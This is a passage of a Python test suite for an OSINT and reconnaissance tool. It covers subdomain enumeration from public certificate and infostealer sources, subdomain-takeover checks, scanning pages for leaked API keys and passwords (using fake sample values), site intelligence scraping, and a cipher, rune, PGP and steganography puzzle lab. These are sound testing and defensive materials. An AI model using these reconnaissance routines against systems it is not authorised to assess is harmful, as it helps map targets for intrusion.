                    "<tr><td><a href='https://Dev.Example.com/'>dev.example.com</a></td></tr><tr><td>cdn.example.com.evil.org</td></tr>"
                    "<tr><td>xexample.com</td></tr></table></html>",
        "hudsonrock": json.dumps({"message": "URLs identified based on Infostealers infections",
                                  "data": {"employees_urls": [{"url": "https://sso.example.com/login", "occurrence": 3}],
                                           "clients_urls": [{"url": "portal.example.com/x"}, {"url": "https://evil.org/"}]}}),
    }

    def fake(self, payloads=None, broken=()):
        payloads = dict(self.PAYLOADS, **(payloads or {}))
        calls = []

        def get(url, **k):
            calls.append(url)
            for key, body in payloads.items():
                if key in url:
                    if key in broken: return None, "The service returned an error (HTTP 503). Try again later."
                    return body.encode(), None
            return None, "offline"
        return calls, get

    def test_each_source_alone(self):
        calls, get = self.fake()
        expect = {
            "_subs_crtsh": ["www.example.com", "dev.example.com", "www.example.com"],
            "_subs_certspotter": ["www.example.com", "pay.example.com"],
            "_subs_hackertarget": ["www.example.com", "mail.example.com", "noip.example.com"],
            "_subs_urlscan": ["shop.example.com", "shop.example.com", "cdn.example.com"],
            "_subs_rapiddns": ["www.example.com", "dev.example.com"],
            "_subs_hudsonrock": ["sso.example.com", "portal.example.com"],
        }
        self.assertEqual(sorted(expect), sorted(s[2].__name__ for s in dork._SUB_SOURCES))
        with mock.patch.object(dork, "_http_get", get):
            for fn, names in expect.items():
                recs, e, note = getattr(dork, fn)("example.com")
                self.assertIsNone(e, fn)
                self.assertEqual([r["name"] for r in recs], names, fn)
                json.dumps(recs)
            ht = dork._subs_hackertarget("example.com")[0]
            self.assertEqual((ht[0]["ip"], "ip" in ht[2]), ("93.184.216.34", False))
            us = dork._subs_urlscan("example.com")[0]
            self.assertEqual((us[0]["seen"], us[0]["ip"], "ip" in us[2]), (("2024-02-03", "2024-02-03"), "192.0.2.7", False))
            crt = dork._subs_crtsh("example.com")[0]
            self.assertEqual((crt[1]["wildcard"], crt[0]["cert"]), (True, ("2020-01-01", "2099-01-01")))
        self.assertTrue(any("rapiddns.io/subdomain/example.com?full=1" in u for u in calls))

    def test_source_errors_and_odd_answers(self):
        odd = {"hackertarget": "API count exceeded - Increase Quota with Membership",
               "rapiddns": "<html><title>Just a moment...</title></html>", "hudsonrock": json.dumps({"message": "x"})}
        calls, get = self.fake(odd)
        with mock.patch.object(dork, "_http_get", get):
            self.assertIn("daily limit", dork._subs_hackertarget("example.com")[1])
            self.assertIn("bot check", dork._subs_rapiddns("example.com")[1])
            self.assertEqual(dork._subs_hudsonrock("example.com")[1], "unexpected answer")
        calls, get = self.fake({"hackertarget": "error check your search parameter"})
        with mock.patch.object(dork, "_http_get", get):
            self.assertIn("unexpected answer", dork._subs_hackertarget("example.com")[1])
        calls, get = self.fake({"hackertarget": ""})
        with mock.patch.object(dork, "_http_get", get):
            self.assertEqual(dork._subs_hackertarget("example.com")[:2], ([], None))        # nothing found is an answer
        for fn in (s[2] for s in dork._SUB_SOURCES):
            for body in (b"", b"null", b"[]", b"{}", b"[1,2]", b'{"results": 5, "data": "y"}', b"\xff\xfe<", b"a,b\n" * 3,
                         b"<html>" + b"x.example.com " * 5):
                with mock.patch.object(dork, "_http_get", lambda url, **k: (body, None)):
                    r = dork._run_source(fn, "example.com")
                self.assertEqual(len(r), 3)
                self.assertTrue(r[0] is None or isinstance(r[0], list), (fn.__name__, body))
        with mock.patch.object(dork, "_http_get", lambda url, **k: 1 / 0):
            self.assertEqual(dork._run_source(dork._subs_crtsh, "example.com"), (None, "failed: ZeroDivisionError", None))

    def test_crtsh_404_is_retried_once(self):
        answers = [(None, "The service returned an error (HTTP 404). Try again later."), (self.PAYLOADS["crt.sh"].encode(), None)]
        with mock.patch.object(dork, "_http_get", lambda url, **k: answers.pop(0)), mock.patch.object(dork, "_CRTSH_PAUSE", 0):
            recs, e, _n = dork._subs_crtsh("example.com")
        self.assertEqual((len(recs), e, answers), (3, None, []))
        with mock.patch.object(dork, "_http_get", lambda url, **k: (None, "x (HTTP 404) y")), mock.patch.object(dork, "_CRTSH_PAUSE", 0):
            self.assertIn("HTTP 404", dork._subs_crtsh("example.com")[1])

    def test_hosts_text(self):
        t = ("a.example.com A.EXAMPLE.COM *.w.example.com https%3A%2F%2Fenc.example.com x-y.example.com. "
             "notexample.com example.com.evil.org q.example.com.evil.org a_b.example.com -bad.example.com " + "l" * 64 + ".example.com")
        self.assertEqual([r["name"] for r in dork._hosts_text(t, "example.com")],
                         ["a.example.com", "w.example.com", "enc.example.com", "x-y.example.com", "a_b.example.com"])

    def test_merge(self):
        calls, get = self.fake(broken=("hudsonrock",))
        with mock.patch.object(dork, "_http_get", get):
            r = dork.subdomains("example.com")
        by = {d["name"]: d for d in r["subdomains"]}
        www = by["www.example.com"]
        self.assertEqual(www["sources"], ["crt.sh", "Cert Spotter", "HackerTarget", "RapidDNS"])
        self.assertEqual((www["certs"], www["first"], www["last"], www["active"]), (2, "2018-01-01", "2099-02-02", True))
        self.assertEqual(www["ips"], ["93.184.216.34"])
        self.assertTrue(by["dev.example.com"]["wildcard"]); self.assertEqual(by["dev.example.com"]["interesting"], "dev")
        self.assertEqual(by["dev.example.com"]["sources"], ["crt.sh", "RapidDNS"])
        shop = by["shop.example.com"]
        self.assertEqual((shop["certs"], shop["active"], shop["seen_first"], shop["seen_last"]), (0, False, "2024-02-03", "2024-02-03"))
        self.assertEqual(by["cdn.example.com"]["sources"], ["urlscan.io"])     # not RapidDNS: that was cdn.example.com.evil.org
        self.assertNotIn("example.com", by)
        st = {s["name"]: s for s in r["sources"]}
        self.assertIn("HTTP 503", st["Hudson Rock"]["error"]); self.assertEqual(st["Hudson Rock"]["count"], 0)
        self.assertNotIn("sso.example.com", by)
        self.assertEqual((st["crt.sh"]["count"], st["HackerTarget"]["count"], st["urlscan.io"]["count"]), (2, 3, 2))
        self.assertEqual(r["answered"], len(dork._SUB_SOURCES) - 1)
        self.assertEqual(r["total"], len(by)); self.assertEqual(r["active"], 3)       # www, pay and the *.dev certificate
        self.assertIsNone(r["resolved"]); self.assertTrue(all(d["resolves"] is None for d in r["subdomains"]))
        names = [d["name"] for d in r["subdomains"]]
        self.assertEqual(names, sorted(names, key=lambda n: list(reversed(n.split(".")))))
        self.assertTrue(all("evil" not in n for n in names))
        json.dumps(r)

    def test_certspotter_page_note(self):
        cs = json.dumps([{"dns_names": [f"c{i}.example.com"], "not_before": "", "not_after": ""} for i in range(100)])
        calls, get = self.fake({"certspotter": cs})
        with mock.patch.object(dork, "_http_get", get):
            self.assertIn("first page", dork._subs_certspotter("example.com")[2])
            self.assertIsNone(dork._subs_rapiddns("example.com")[2])

    def test_resolve(self):
        asked = []

        def dq(name, rtype, cache=True):
            asked.append((name, rtype, cache))
            if name.startswith("www."): return {"answers": ["93.184.216.34"], "ad": False, "nx": False}
            if name.startswith("mail."): return {"error": "DNS is not reachable."}
            if name.startswith("pay."): return {"answers": [], "ad": False, "nx": False}     # no A record: AAAA is asked too
            return {"answers": [], "ad": False, "nx": True}
        calls, get = self.fake()
        with mock.patch.object(dork, "_http_get", get), mock.patch.object(dork, "dns_query", dq):
            r = dork.subdomains("example.com", resolve=True)
        by = {d["name"]: d for d in r["subdomains"]}
        self.assertEqual((by["www.example.com"]["resolves"], by["www.example.com"]["dns"]), (True, ["93.184.216.34"]))
        self.assertIsNone(by["mail.example.com"]["resolves"])                     # a failed lookup is not "does not exist"
        self.assertFalse(by["noip.example.com"]["resolves"])
        self.assertFalse(by["pay.example.com"]["resolves"])
        self.assertIn(("pay.example.com", "AAAA", False), asked)
        self.assertTrue(all(c is False for _n, _t, c in asked))                   # mass lookups do not flood the answer cache
        self.assertEqual(r["resolved"]["checked"] + r["resolved"]["failed"], r["total"])
        self.assertEqual((r["resolved"]["resolving"], r["resolved"]["failed"], r["resolved"]["skipped"]), (1, 1, 0))
        asked.clear()
        with mock.patch.object(dork, "_http_get", get), mock.patch.object(dork, "dns_query", dq), \
                mock.patch.object(dork, "_RESOLVE_MAX", 3):
            r = dork.subdomains("example.com", resolve=True)
        self.assertEqual(r["resolved"]["skipped"], r["total"] - 3)
        first = {n for n, t, _c in asked if t == "A"}
        self.assertEqual(len(first), 3)
        interesting = {n for n, d in by.items() if d["interesting"]}
        self.assertEqual(len(interesting), 2)
        self.assertTrue(interesting <= first, first)                               # the often-sensitive names go first,
        self.assertTrue(all(by[n]["active"] for n in first - interesting))          # then names with a valid certificate

    def test_takeover_uses_dns_and_recently_expired_names(self):
        import datetime
        old = (datetime.date.today() - datetime.timedelta(days=100)).isoformat()
        subs = {"domain": "example.com", "total": 5, "source": "x", "subdomains": [
            {"name": "a.example.com", "active": True, "wildcard": False, "last": "2099-01-01", "sources": ["crt.sh"]},
            {"name": "b.example.com", "active": False, "wildcard": False, "last": "", "sources": ["HackerTarget"]},
            {"name": "c.example.com", "active": False, "wildcard": False, "last": old, "sources": ["crt.sh"]},
            {"name": "d.example.com", "active": False, "wildcard": False, "last": "2015-01-01", "sources": ["crt.sh"]},
            {"name": "e.example.com", "active": False, "wildcard": True, "last": "", "sources": ["HackerTarget"]}]}
        with mock.patch.object(dork, "subdomains", lambda d: subs), mock.patch.object(dork, "takeover_check", lambda h: None):
            r = dork.takeover_scan("example.com")
        self.assertEqual(r["names"], ["example.com", "a.example.com", "b.example.com", "c.example.com"])

    def test_page_and_cli_text(self):
        page = dork.web_route("/")[2].decode()
        for needle in ('id="subs-resolve"', "function subsCsv", "Filter names", "sources answered", "Download CSV"):
            self.assertIn(needle, page)


class TestSelfHealing(unittest.TestCase):
    def setUp(self):
        dork._EXT_CACHE.clear(); dork._SOURCES.clear()
        self.addCleanup(dork._SOURCES.clear); self.addCleanup(dork._EXT_CACHE.clear)

    def opener(self, script):
        """Fake urllib opener: each call takes the next item (bytes = body, int = HTTP error, Exception = raise)."""
        calls = []

        class Resp:
            def __init__(self, b): self.b = b
            def read(self, n): return self.b
            def __enter__(self): return self
            def __exit__(self, *a): pass

        class Op:
            def open(self, req, timeout=None):
                calls.append(req.full_url)
                x = script.pop(0)
                if isinstance(x, int): raise urllib.error.HTTPError(req.full_url, x, "err", {}, None)
                if isinstance(x, Exception): raise x
                return Resp(x)
        return mock.patch("urllib.request.build_opener", lambda *a: Op()), calls

    def test_retry_on_transient_errors(self):
        p, calls = self.opener([503, ConnectionResetError("reset"), b"ok"])
        with p, mock.patch("time.sleep"):
            self.assertEqual(dork._http_get("https://src.example/a"), (b"ok", None))
        self.assertEqual(len(calls), 3)

    def test_no_retry_on_real_answers(self):
        p, calls = self.opener([404])
        with p, mock.patch("time.sleep"):
            body, e = dork._http_get("https://src.example/b")
        self.assertIsNone(body); self.assertIn("404", e); self.assertEqual(len(calls), 1)
        self.assertEqual(dork._SOURCES["src.example"]["fails"], 0)       # a 404 is not an outage

    def test_circuit_breaker_and_recovery(self):
        import time
        p, calls = self.opener([503] * 9 + [b"back"])
        with p, mock.patch("time.sleep"):
            for i in range(3): dork._http_get(f"https://down.example/{i}")
            n = len(calls)
            body, e = dork._http_get("https://down.example/x")
            self.assertEqual(len(calls), n)                               # rested: no request at all
            self.assertIn("automatic retry", e)
            dork._SOURCES["down.example"]["until"] = time.time() - 1      # cooldown over
            self.assertEqual(dork._http_get("https://down.example/y"), (b"back", None))
        self.assertEqual(dork._SOURCES["down.example"]["fails"], 0)

    def test_stale_cache_when_source_is_down(self):
        import time
        dork._EXT_CACHE["https://s.example/q"] = (time.time() - 3600, b"old answer")   # expired but recent
        p, calls = self.opener([503, 503, 503])
        with p, mock.patch("time.sleep"):
            self.assertEqual(dork._http_get("https://s.example/q"), (b"old answer", None))
        self.assertEqual(dork._SOURCES["s.example"]["stale"], 1)

    def test_reset_sources(self):
        dork._source_state("x.example").update(fails=5, until=9e12)
        dork.reset_sources()
        self.assertEqual(dork._SOURCES["x.example"]["until"], 0.0)

    def test_subdomains_survive_a_dead_source(self):
        def fake(url, **k):
            if "crt.sh" in url: return None, "The service is unreachable: timed out"
            if "certspotter" in url:
                return json.dumps([{"dns_names": ["a.example.com", "*.b.example.com", "evil.org"], "not_before": "2024-01-01T00:00:00Z",
                                    "not_after": "2099-01-01T00:00:00Z"}]).encode(), None
            return None, "HTTP 503"
        with mock.patch.object(dork, "_http_get", fake):
            r = dork.subdomains("example.com")
        self.assertEqual([x["name"] for x in r["subdomains"]], ["a.example.com", "b.example.com"])
        st = {s["name"]: s for s in r["sources"]}
        self.assertEqual((st["Cert Spotter"]["count"], st["Cert Spotter"]["error"]), (2, None))
        self.assertIn("timed out", st["crt.sh"]["error"])
        self.assertEqual(r["answered"], 1)
        with mock.patch.object(dork, "_http_get", lambda url, **k: (None, "le")):
            r = dork.subdomains("example.com")
        self.assertTrue(r["error"].startswith("No source answered. crt.sh: le"))
        self.assertEqual(len(r["sources"]), len(dork._SUB_SOURCES))


class TestAttackerView(unittest.TestCase):
    def test_secrets(self):
        txt = ('a="' + FAKE_AWS_KEY + '" b="ghp_' + "a" * 36 + '" c="xoxb-123456789012-abcdefghij" '
               'd="AIza' + "B" * 35 + '" e="sk_live_' + "c" * 24 + '" mongodb+srv://admin:s3cret@db.example.net/x')
        kinds = {f["kind"].split(" (")[0] for f in dork.find_secrets(txt, "x.js")}
        self.assertEqual(kinds, {"AWS access key", "GitHub token", "Slack token", "Google API key", "Stripe live secret key",
                                 "Password in connection string"})
        for f in dork.find_secrets(txt): self.assertNotIn("QWERTYUIOPASDFGH", f["value"])
        for clean in ("pk_live_" + "x" * 24, "AKIA123", "sk_test_" + "x" * 30, "https://user@example.com/", "no secrets here"):
            self.assertEqual(dork.find_secrets(clean), [], clean)
        import time
        t = time.time(); dork.find_secrets("AKIA" * 200000 + "sk_live_" * 100000 + "-----BEGIN " * 100000); self.assertLess(time.time() - t, 3)

    def test_site_intel(self):
        i = dork.site_intel('<title>Bolt</title><meta name="description" content="Legjobb bolt">'
                            '<a href="mailto:a@bolt.hu?subject=x">m</a><a href="tel:+36 1 234 5678">t</a>'
                            '<a href="https://instagram.com/bolt">i</a><a href="https://www.bolt.hu/x">belső</a><a href="/y">belső2</a>'
                            '<script src="https://www.googletagmanager.com/gtm.js"></script><script src="/js/a.js"></script>'
                            '<form action="/upload" method="post"><input type="file"></form><!-- old api key: removed -->'
                            '<!--[if IE]>x<![endif]--> server 192.168.10.20', "https://www.bolt.hu/")
        self.assertEqual((i["title"], i["description"]), ("Bolt", "Legjobb bolt"))
        self.assertEqual(i["emails"], ["a@bolt.hu"]); self.assertEqual(i["phones"], ["+36 1 234 5678"])
        self.assertEqual(i["social"], [{"site": "Instagram", "url": "https://instagram.com/bolt"}])
        self.assertEqual(i["third_party"], [{"host": "www.googletagmanager.com", "count": 1}])
        self.assertEqual(i["scripts"], ["https://www.bolt.hu/js/a.js"])
        self.assertTrue(i["forms"][0]["upload"]); self.assertEqual(i["comments"], ["old api key: removed"])
        self.assertEqual(i["private_ips"], ["192.168.10.20"]); self.assertEqual((i["links_internal"], i["links_external"]), (2, 1))
        dork.site_intel("<" * 100000 + "<!--" * 10000, "https://x.example/")         # hostile markup: no crash

    def test_mmh3_and_favicon(self):
        for data, h in ((b"", 0), (b"hello", 613153351), (b"foo", -156908512), (b"The quick brown fox jumps over the lazy dog", 776992547)):
            self.assertEqual(dork.mmh3_32(data), h)
        f = dork.favicon_hash(b"\x00\x00\x01\x00icon")
        self.assertIn(f"http.favicon.hash%3A{f['mmh3']}", f["links"][0][1])

    def test_takeover(self):
        dns = {("shop.example.com", "CNAME"): {"answers": ["x.myshopify.com."], "ad": False, "nx": False},
               ("old.example.com", "CNAME"): {"answers": ["gone-app.azurewebsites.net."], "ad": False, "nx": False},
               ("gone-app.azurewebsites.net", "A"): {"answers": [], "ad": False, "nx": True},
               ("ok.example.com", "CNAME"): {"answers": ["y.myshopify.com."], "ad": False, "nx": False},
               ("plain.example.com", "CNAME"): {"answers": [], "ad": False, "nx": False}}
        pages = {"https://shop.example.com/": b"<h1>Sorry, this shop is currently unavailable.</h1>", "https://ok.example.com/": b"<h1>My shop</h1>"}
        with mock.patch.object(dork, "dns_query", lambda n, t: dns.get((n, t), {"answers": [], "ad": False, "nx": False})), \
                mock.patch.object(dork, "_wc_fetch", lambda u, *a, **k: (200, {}, pages.get(u, b""), None)):
            self.assertEqual(dork.takeover_check("shop.example.com")["service"], "Shopify")
            self.assertIn("NXDOMAIN", dork.takeover_check("old.example.com")["evidence"])
            self.assertIsNone(dork.takeover_check("ok.example.com"))
            self.assertIsNone(dork.takeover_check("plain.example.com"))


def _png(w, h, pix, text=None):
    import struct, zlib
    raw = b"".join(b"\x00" + bytes(pix[y * w * 3:(y + 1) * w * 3]) for y in range(h))
    ch = lambda t, b: struct.pack(">I", len(b)) + t + b + struct.pack(">I", zlib.crc32(t + b) & 0xffffffff)
    out = b"\x89PNG\r\n\x1a\n" + ch(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
    if text: out += ch(b"tEXt", b"Comment\x00" + text)
    return out + ch(b"IDAT", zlib.compress(raw)) + ch(b"IEND", b"")


class TestPuzzleLab(unittest.TestCase):
    """Cicada 3301 style puzzle lab: ciphers, runes, PGP, steganography."""
    PT = ("the quick brown fox jumps over the lazy dog and then it went home because it was time to sleep "
          "after a very long day of work in the field")

    def best(self, text, key=""):
        return dork.cipher_lab(text, key)["best"]

    def test_encodings(self):
        import base64
        cases = {base64.b64encode(b"meet me at the old church").decode(): ("Base64", "meet me at the old church"),
                 base64.b32encode(b"hello world secret").decode(): ("Base32", "hello world secret"),
                 b"the hidden message".hex(): ("Hex", "the hidden message"),
                 " ".join(format(c, "08b") for c in b"hello there"): ("Binary", "hello there"),
                 ".... . .-.. .-.. --- / .-- --- .-. .-.. -..": ("Morse", "HELLO WORLD"),
                 "8 5 12 12 15": ("A1Z26 (A=1 … Z=26)", "HELLO"),
                 "72 101 108 108 111 32 116 104 101 114 101": ("Decimal ASCII", "Hello there"),
                 "w6==@ H@C=5 E92E :D 2 D64C6E": ("ROT47", "Hello world that is a secret")}
        for ct, (method, pt) in cases.items():
            b = self.best(ct)
            self.assertIsNotNone(b, ct)
            self.assertEqual((b["method"], b["text"]), (method, pt), ct)

    def test_classic_ciphers(self):
        self.assertEqual(self.best("Wkh txlfn eurzq ira mxpsv ryhu wkh odcb grj")["key"], "3")
        self.assertEqual(self.best("Uryyb jbeyq guvf vf n frperg")["method"], "ROT13")
        self.assertEqual(self.best("Gsv jfrxp yildm ulc qfnkh levi gsv ozab wlt")["method"], "Atbash")
        x = bytes(b ^ 0x5A for b in b"find the next clue in the image").hex()
        b = self.best(x)
        self.assertEqual((b["method"], b["key"], b["text"]), ("Single-byte XOR", "0x5a", "find the next clue in the image"))

    def test_vigenere_without_key(self):
        for key in ("cicada", "key", "primes", "divinity"):
            b = self.best(dork.vigenere(self.PT, key, decrypt=False))
            self.assertEqual((b["key"], b["text"]), (key.upper(), self.PT), key)
        hu = ("a titkos üzenet a régi könyvtár harmadik polcán van a kék könyv mögött ahol senki sem keresi soha "
              "mert mindenki azt hiszi hogy ott csak por van")
        self.assertEqual(self.best(dork.vigenere(hu, "kulcs", decrypt=False))["text"], hu)          # Hungarian too
        self.assertEqual(self.best(dork.vigenere(self.PT, "zebra", decrypt=False), key="zebra")["text"], self.PT)

    def test_no_false_answer_on_noise(self):
        import random
        rnd = random.Random(3301)
        for _ in range(60):          # random letters of a useful length: never a confident "solution"
            noise = "".join(rnd.choice("abcdefghijklmnopqrstuvwxyz    ") for _ in range(rnd.randint(25, 120)))
            self.assertIsNone(self.best(noise), noise)
        self.assertGreater(dork.text_score("The quick brown fox jumps over the lazy dog"), 50)
        self.assertLess(dork.text_score("Xqzv kpwj lmnr bdfg"), 25)
        r = dork.cipher_lab("x" * 30000)                      # long input is cut, not slow
        self.assertEqual(r["stats"]["length"], 20000)

    def test_statistics(self):
        st = dork.cipher_lab(self.PT)["stats"]
        self.assertGreater(st["ioc"], 0.05)
        self.assertEqual(st["frequency"][0]["char"], "e")
        self.assertIn("Vigenère", dork.cipher_lab(dork.vigenere(self.PT * 2, "cicada", False))["hint"])

    def test_gematria_primus(self):
        self.assertEqual(len(dork.GEMATRIA), 29)
        self.assertTrue(all(dork._is_prime(p) for _, _, p in dork.GEMATRIA))
        self.assertEqual([p for _, _, p in dork.GEMATRIA], sorted(p for _, _, p in dork.GEMATRIA))
        runes = dork.latin_to_runes("A WARNING BELIEVE NOTHING")
        self.assertEqual(runes, "ᚪ•ᚹᚪᚱᚾᛝ•ᛒᛖᛚᛁᛖᚢᛖ•ᚾᚩᚦᛝ")
        r = dork.runes_info(runes)
        self.assertEqual((r["direct"], r["sum"], r["sum_prime"], r["runes"]), ("A WARNING BELIEUE NOTHING", 821, True, 17))
        self.assertEqual(dork.latin_to_runes("THE QUICK"), "ᚦᛖ•ᚳᚹᚢᛁᚳᚳ")                         # TH one rune, Q = CW, K = C
        shifted = "".join(dork.GEMATRIA[(dork._RUNE_IDX[c] + 7) % 29][0] if c in dork._RUNE_IDX else c for c in runes)
        self.assertEqual(dork.runes_info(shifted)["candidates"][0]["text"], "A WARNING BELIEUE NOTHING")
        atb = "".join(dork.GEMATRIA[28 - dork._RUNE_IDX[c]][0] if c in dork._RUNE_IDX else c for c in runes)
        self.assertEqual(dork.runes_info(atb)["candidates"][0]["text"], "A WARNING BELIEUE NOTHING")
        kr = [dork._RUNE_IDX[c] for c in dork.latin_to_runes("DIVINITY") if c in dork._RUNE_IDX]
        out, k = [], 0
        for c in runes:
            if c in dork._RUNE_IDX: out.append(dork.GEMATRIA[(dork._RUNE_IDX[c] + kr[k % len(kr)]) % 29][0]); k += 1
            else: out.append(c)
        vig = dork.runes_info("".join(out), "DIVINITY")["candidates"]
        self.assertIn("A WARNING BELIEUE NOTHING", [c["text"] for c in vig[:2]])
        self.assertIn("error", dork.runes_info("no runes here"))

    def test_pgp(self):
        import base64
        # a public key, a user ID and a signature, built by hand: the parser must give gpg's own fingerprint
        body = bytes([4]) + (1700000000).to_bytes(4, "big") + bytes([22]) + b"\x09\x2b\x06\x01\x04\x01\xda\x47\x0f\x01" + b"\x01\x07" + b"\x40" + b"\x11" * 32
        import hashlib
        fp = hashlib.sha1(b"\x99" + len(body).to_bytes(2, "big") + body).hexdigest().upper()
        uid = b"Cicada Test <c@example.org>"
        hashed = bytes([5, 2]) + (1700000100).to_bytes(4, "big") + bytes([22, 33, 4]) + bytes.fromhex(fp)
        unhashed = bytes([9, 16]) + bytes.fromhex(fp[-16:])
        sig = bytes([4, 0x13, 22, 8]) + len(hashed).to_bytes(2, "big") + hashed + len(unhashed).to_bytes(2, "big") + unhashed + b"\xab\xcd" + b"\x00" * 10
        pk = lambda tag, b: bytes([0xC0 | tag, len(b)]) + b
        data = pk(6, body) + pk(13, uid) + pk(2, sig)
        crc = base64.b64encode(dork._crc24(data).to_bytes(3, "big")).decode()
        armor = "-----BEGIN PGP PUBLIC KEY BLOCK-----\n\n" + base64.b64encode(data).decode() + "\n=" + crc + "\n-----END PGP PUBLIC KEY BLOCK-----\n"
        r = dork.pgp_parse(armor)
        b = r["blocks"][0]
        self.assertTrue(b["crc_ok"])
        key, user, s = b["packets"]
        self.assertEqual((key["fingerprint"], key["key_id"], key["algo"]), (fp, fp[-16:], "EdDSA (Ed25519)"))
        self.assertTrue(key["created"].startswith("2023-11-14"))
        self.assertEqual(user["user_id"], "Cicada Test <c@example.org>")
        self.assertEqual((s["hash"], s["issuer_key_id"], s["issuer_fingerprint"]), ("SHA-256", fp[-16:], fp))
        self.assertIn(fp[-16:], r["key_ids"])
        self.assertFalse(dork.pgp_parse(armor.replace("=" + crc, "=AAAA"))["blocks"][0]["crc_ok"])     # tampered
        clear = ("-----BEGIN PGP SIGNED MESSAGE-----\nHash: SHA256\n\nWelcome again.\n- --dash escaped\n"
                 "-----BEGIN PGP SIGNATURE-----\n\n" + base64.b64encode(pk(2, sig)).decode() + "\n-----END PGP SIGNATURE-----\n")
        r = dork.pgp_parse(clear)
        self.assertEqual(r["blocks"][0]["signed_text"], "Welcome again.\n--dash escaped")
        self.assertEqual(r["blocks"][0]["headers"], ["Hash: SHA256"])
        self.assertEqual(r["blocks"][1]["packets"][0]["issuer_key_id"], fp[-16:])
        self.assertIn("error", dork.pgp_parse("nothing"))
        dork.pgp_parse("-----BEGIN PGP MESSAGE-----\n\n" + base64.b64encode(os.urandom(300)).decode() + "\n-----END PGP MESSAGE-----")  # garbage: no crash
        dork.pgp_parse("-----BEGIN PGP SIGNED MESSAGE-----\n" * 2000)                        # hostile: fast, no crash

    def test_pgp_compressed_literal(self):
        import base64, zlib
        lit = b"b" + bytes([4]) + b"m.tx" + (0).to_bytes(4, "big") + b"the secret is 3301"
        lit_pkt = bytes([0xC0 | 11, len(lit)]) + lit
        comp = bytes([2]) + zlib.compress(lit_pkt)
        data = bytes([0xC0 | 8, len(comp)]) + comp
        r = dork.pgp_parse("-----BEGIN PGP MESSAGE-----\n\n" + base64.b64encode(data).decode() + "\n-----END PGP MESSAGE-----")
        inner = r["blocks"][0]["packets"][0]["inner"][0]
        self.assertEqual((inner["filename"], inner["text"]), ("m.tx", "the secret is 3301"))

    def test_stego(self):
        import io, zipfile
        msg = b"3301 hidden in the bits\x00"
        bits = [int(b) for c in msg for b in format(c, "08b")]
        pix = [200] * (40 * 10 * 3)
        for i, bit in enumerate(bits): pix[i] = (pix[i] & ~1) | bit
        r = dork.stego_scan(_png(40, 10, pix, b"look closer"))
        self.assertEqual(r["type"], "PNG image")
        self.assertIn(("PNG tEXt: Comment", "look closer"), r["texts"])
        self.assertIn(("Hidden text in the lowest bits (LSB, RGB)", "3301 hidden in the bits"), r["texts"])
        z = io.BytesIO(); zf = zipfile.ZipFile(z, "w"); zf.writestr("secret.txt", "welcome pilgrim"); zf.close()
        clean = _png(4, 4, [5] * 48)
        r = dork.stego_scan(clean + z.getvalue())
        self.assertEqual((r["end_offset"], r["trailing_bytes"]), (len(clean), len(z.getvalue())))
        self.assertEqual(r["embedded"][0], {"offset": len(clean), "type": "ZIP archive"})
        self.assertTrue(any("archive" in f for f in r["findings"]))
        jpg = (b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xfe\x00\x0ehello cicada"
               b"\xff\xda\x00\x08\x01\x01\x00\x00?\x00\x12\x34\xff\xd9Visit http://example.onion")
        r = dork.stego_scan(jpg)
        self.assertIn(("JPEG comment (COM)", "hello cicada"), r["texts"])
        self.assertIn(("After the end of the file", "Visit http://example.onion"), r["texts"])
        r = dork.stego_scan(clean)                                            # no false alarm
        self.assertEqual((r["findings"], r["embedded"], r["texts"]), ([], [], []))
        for junk in (b"", b"\x89PNG\r\n\x1a\n" + b"\xff" * 50, b"\xff\xd8\xff" + b"\xff" * 30, os.urandom(5000)):
            dork.stego_scan(junk)                                             # hostile files: no crash

    def test_routes(self):
        st, _, body, _ = dork.web_route("/api/puzzle?text=" + urllib.parse.quote("Uryyb jbeyq"))
        self.assertEqual((st, json.loads(body)["best"]["text"]), (200, "Hello world"))
        st, _, body, _ = dork.web_route("/api/runes?text=" + urllib.parse.quote("A WARNING"))
        d = json.loads(body)
        self.assertEqual((st, d["input_runes"], d["direct"]), (200, "ᚪ•ᚹᚪᚱᚾᛝ", "A WARNING"))
        self.assertEqual(dork.web_route("/api/pgp?text=x")[0], 400)
        self.assertEqual(dork.web_route("/api/puzzle?text=")[0], 400)
        self.assertEqual(dork.web_route("/api/puzzle?text=" + "a" * 100000)[0], 200)
        self.assertEqual(dork.web_route("/api/runes?text=" + urllib.parse.quote("ᚠᛝ" * 20000))[0], 200)      # more runes than primes below 20000
        self.assertEqual(dork._primes(6), [2, 3, 5, 7, 11, 13])

    def test_cli(self):
        def run(*args, stdin=None):
            return subprocess.run([sys.executable, SCRIPT, *args], input=stdin or "", capture_output=True, text=True, encoding="utf-8", env=ENV, timeout=60)
        r = run("--puzzle", "Uryyb", "jbeyq", "guvf", "vf", "n", "frperg")
        self.assertEqual(r.returncode, 0); self.assertIn("Hello world this is a secret", r.stdout)
        r = run("--puzzle", "-", stdin="... --- ...")
        self.assertIn("SOS", r.stdout)
        r = run("--puzzle", "Vpg", "--key", "cicada")
        self.assertIn("Vigenère (given key) [cicada]", r.stdout)
        r = run("--runes", "A WARNING")
        self.assertEqual(r.returncode, 0); self.assertIn("ᚪ•ᚹᚪᚱᚾᛝ", r.stdout)
        self.assertEqual(run("--puzzle").returncode, 1)
        self.assertEqual(run("--pgp", "/nincs/ilyen").returncode, 1)
        with tempfile.NamedTemporaryFile("wb", suffix=".png", delete=False) as f:
            f.write(_png(4, 4, [5] * 48) + b"PK\x03\x04hidden")
        try:
            r = run("--stego", f.name)
            self.assertEqual(r.returncode, 2); self.assertIn("AFTER the end", r.stdout)
        finally:
            os.unlink(f.name)
        self.assertEqual(run("--stego", "/nincs/ilyen").returncode, 1)


class TestReconTools(unittest.TestCase):
    """Standalone takeover scan, TLS, favicon and e-mail address checks; the doctor."""

    def test_email_check(self):
        dns = {("gmail.com", "MX"): {"answers": ["5 gmail-smtp-in.l.google.com."], "nx": False},
               ("nullmx.example", "MX"): {"answers": ["0 ."], "nx": False},
               ("gone.example", "MX"): {"answers": [], "nx": True}}
        with mock.patch.object(dork, "dns_query", lambda n, t: dns.get((n, t), {"answers": [], "nx": False})):
            r = dork.email_check("John.Doe+shop@Gmail.com")
            self.assertEqual((r["address"], r["provider"], r["deliverable"], r["free"]), ("John.Doe+shop@gmail.com", "Google Workspace / Gmail", True, True))
            self.assertTrue(any("john.doe@gmail.com" in f.lower() for f in r["facts"]))
            self.assertTrue(any("johndoe@gmail.com" in f for f in r["facts"]))
